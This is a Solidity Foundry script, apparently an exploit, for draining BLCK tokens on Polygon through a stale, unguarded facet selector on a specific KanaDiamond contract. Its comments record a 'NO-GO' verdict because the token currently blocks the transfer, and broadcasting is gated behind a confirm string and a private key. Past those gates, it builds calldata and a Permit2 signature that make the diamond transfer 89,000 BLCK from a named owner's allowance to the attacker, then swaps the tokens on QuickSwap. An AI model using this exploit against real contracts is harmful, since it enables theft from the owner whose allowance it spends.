// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function readFile(string calldata path) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function load(address target, bytes32 slot) external view returns (bytes32);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address,address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
}
interface IRouter {
    function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns (uint256[] memory);
}

/// @notice EX-247 guarded package for KanaDiamond stale facet selector 0xf5d29362 -> 0x3bddfe81...
/// LIVE VERDICT IS NO-GO: the only remaining allowance pair is BLCK owner 0x3f80... (89,000 BLCK,
/// allowance 100,000 BLCK), but BLCK.transferFrom requires stor10[from]==1 and stor10[owner]==0
/// (verified at Polygon block 99,928,318). Even if bypassed, the single QuickSwap pair has only
/// 18.4065 WMATIC (~$1.00) and the 89,000 BLCK quote is ~18.4065 WMATIC gross < $5.
/// Dry-run is default; broadcast requires explicit CONFIRM_BROADCAST and PRIVATE_KEY, and an
/// extra on-chain guard requiring stor10[owner]==1 and allowance/balance sufficient (so it aborts
/// at current state). No key is ever logged.
contract XyraDrainDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant DIAMOND = 0xA1BB807fF6701f4e1b404Eb35Da55d8E9f3fb25c;
    address constant FACET = 0x3bddfe817B98c35c26376DCB1c1E3517B9E955cf;
    address constant OWNER = 0x3f80A4947a59406501D0e4216b9D1539DBE38fAd;
    address constant BLCK = 0xb986A63DBB567E2DBB97436ae917cEaB4C50407c;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant WMATIC = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant QS_ROUTER = 0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    uint256 constant DRAIN_AMOUNT = 89000e18;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX247_NO_GO");

    event log(string key, uint256 val);

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s)); ok;
    }
    function _log(string memory s, uint256 v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v)); ok;
    }
    function _hexToBytes(string memory s) internal pure returns (bytes memory) {
        bytes memory b = bytes(s);
        require(b.length >= 2 && b[0] == '0' && (b[1] == 'x' || b[1] == 'X'), "hex");
        bytes memory out = new bytes((b.length - 2) / 2);
        for (uint256 i = 0; i < out.length; i++) {
            uint8 hi = uint8(b[2 + i * 2]);
            uint8 lo = uint8(b[3 + i * 2]);
            hi = hi >= 97 ? hi - 87 : (hi >= 65 ? hi - 55 : hi - 48);
            lo = lo >= 97 ? lo - 87 : (lo >= 65 ? lo - 55 : lo - 48);
            out[i] = bytes1(hi * 16 + lo);
        }
        return out;
    }
    function _writeAddr(bytes memory buf, uint256 off, address a) internal pure {
        bytes32 w = bytes32(uint256(uint160(a)));
        assembly { mstore(add(add(buf, 32), off), w) }
    }
    function _writeU256(bytes memory buf, uint256 off, uint256 v) internal pure {
        bytes32 w = bytes32(v);
        assembly { mstore(add(add(buf, 32), off), w) }
    }
    function _digest(address token, uint160 amount, uint48 exp, uint48 nonce, address spender, uint256 deadline)
        internal view returns (bytes32)
    {
        bytes32 domain = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,uint256 chainId,address verifyingContract)"),
            keccak256("Permit2"), block.chainid, PERMIT2));
        bytes32 detailsHash = keccak256(abi.encode(
            keccak256("PermitDetails(address token,uint160 amount,uint48 expiration,uint48 nonce)"),
            token, amount, exp, nonce));
        bytes32 structHash = keccak256(abi.encode(
            keccak256("PermitSingle(PermitDetails details,address spender,uint256 sigDeadline)PermitDetails(address token,uint160 amount,uint48 expiration,uint48 nonce)"),
            detailsHash, spender, deadline));
        return keccak256(abi.encodePacked("\x19\x01", domain, structHash));
    }
    function _buildCalldata(address attacker, bytes memory sig) internal returns (bytes memory out) {
        bytes memory pref = _hexToBytes(vm.readFile("prefix_f5d29362.hex"));
        out = new bytes(pref.length + 64 + 384);
        for (uint i = 0; i < pref.length; i++) out[i] = pref[i];
        _writeAddr(out, 0x284, attacker); // receiver slot from historical head
        uint256 sigOff = 0x1c4;
        for (uint i = 0; i < sig.length; i++) out[sigOff + i] = sig[i];
        _writeU256(out, 0x304, 1);          // SwapData[] length
        _writeU256(out, 0x324, 0x20);       // element offset
        uint256 e = 0x344;
        _writeAddr(out, e + 0*32, BLCK);       // callTo = BLCK token
        _writeAddr(out, e + 1*32, WMATIC);     // approveTo
        _writeAddr(out, e + 2*32, WPOL);       // sendingAssetId (diamond WPOL dust >=1)
        _writeAddr(out, e + 3*32, WPOL);       // receivingAssetId
        _writeU256(out, e + 4*32, 1);          // fromAmount = 1
        _writeU256(out, e + 5*32, 0xe0);       // callData offset
        _writeU256(out, e + 6*32, 0);          // requiresDeposit = false
        _writeU256(out, e + 7*32, 100);        // bytes length: transferFrom(address,address,uint256)
        uint256 cd = e + 8*32;
        out[cd] = 0x23; out[cd+1] = 0xb8; out[cd+2] = 0x72; out[cd+3] = 0xdd;
        for (uint i = 4; i < 32; i++) out[cd+i] = 0x00;
        _writeAddr(out, cd+4, OWNER);
        _writeAddr(out, cd+36, attacker);
        _writeU256(out, cd+68, DRAIN_AMOUNT);
    }

    function run() external {
        require(block.chainid == 137, "ABORT: wrong chain id (want Polygon 137)");
        require(DIAMOND.code.length == 4152, "ABORT: diamond code size changed");
        require(FACET.code.length == 7808, "ABORT: facet code size changed");
        (bool ok, bytes memory ret) = DIAMOND.staticcall(abi.encodeWithSelector(bytes4(0xcdffacc6), bytes4(0xf5d29362)));
        require(ok, "ABORT: facetAddress call failed");
        address facet = address(uint160(uint256(bytes32(ret))));
        require(facet == FACET, "ABORT: f5d29362 facet mapping changed");

        bytes32 ownerFlagSlot = keccak256(abi.encode(OWNER, uint256(10)));
        uint256 stor10Owner = uint256(vm.load(BLCK, ownerFlagSlot));
        uint256 bal = IERC20(BLCK).balanceOf(OWNER);
        uint256 allow = IERC20(BLCK).allowance(OWNER, DIAMOND);
        _log("DRY_RUN preflight: facet f5d29362 mapped to unguarded stale facet", 1);
        _log("BLCK owner balance", bal);
        _log("BLCK owner allowance to diamond", allow);
        _log("BLCK stor10[owner] (transferFrom requires 1)", stor10Owner);
        _log("EX-247 NO-GO: remaining path blocked by BLCK stor10[owner]=0; hypothetical gross ~18.4065 WMATIC (~$0.998) < $5.", 0);

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        if (!armed) {
            _log("DRY_RUN: no tx sent. Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX247_NO_GO and PRIVATE_KEY only if state has changed and you accept NO-GO risk.", 0);
            return;
        }
        require(stor10Owner == 1, "ABORT: BLCK transferFrom still blocked (stor10[owner]!=1); NO-GO");
        require(bal >= DRAIN_AMOUNT && allow >= DRAIN_AMOUNT, "ABORT: balance/allowance insufficient");
        require(IERC20(WPOL).balanceOf(DIAMOND) >= 1, "ABORT: diamond WPOL dust < 1");
        address attacker = vm.addr(pk);
        uint48 exp = type(uint48).max;
        uint256 deadline = type(uint256).max;
        bytes32 digest = _digest(WPOL, 1, exp, 0, DIAMOND, deadline);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory data = _buildCalldata(attacker, abi.encodePacked(r, s, v));
        vm.startBroadcast(pk);
        (bool callOk, ) = DIAMOND.call(data);
        require(callOk, "ABORT: diamond call reverted");
        require(IERC20(BLCK).balanceOf(attacker) >= DRAIN_AMOUNT, "ABORT: drain failed");
        IERC20(BLCK).approve(QS_ROUTER, type(uint256).max);
        address[] memory path = new address[](2); path[0] = BLCK; path[1] = WMATIC;
        IRouter(QS_ROUTER).swapExactTokensForTokens(DRAIN_AMOUNT, 0, path, attacker, type(uint256).max);
        vm.stopBroadcast();
        _log("BROADCASTED EX-247 NO-GO path (state had changed); review before use.", 0);
        ret; ok;
    }
}
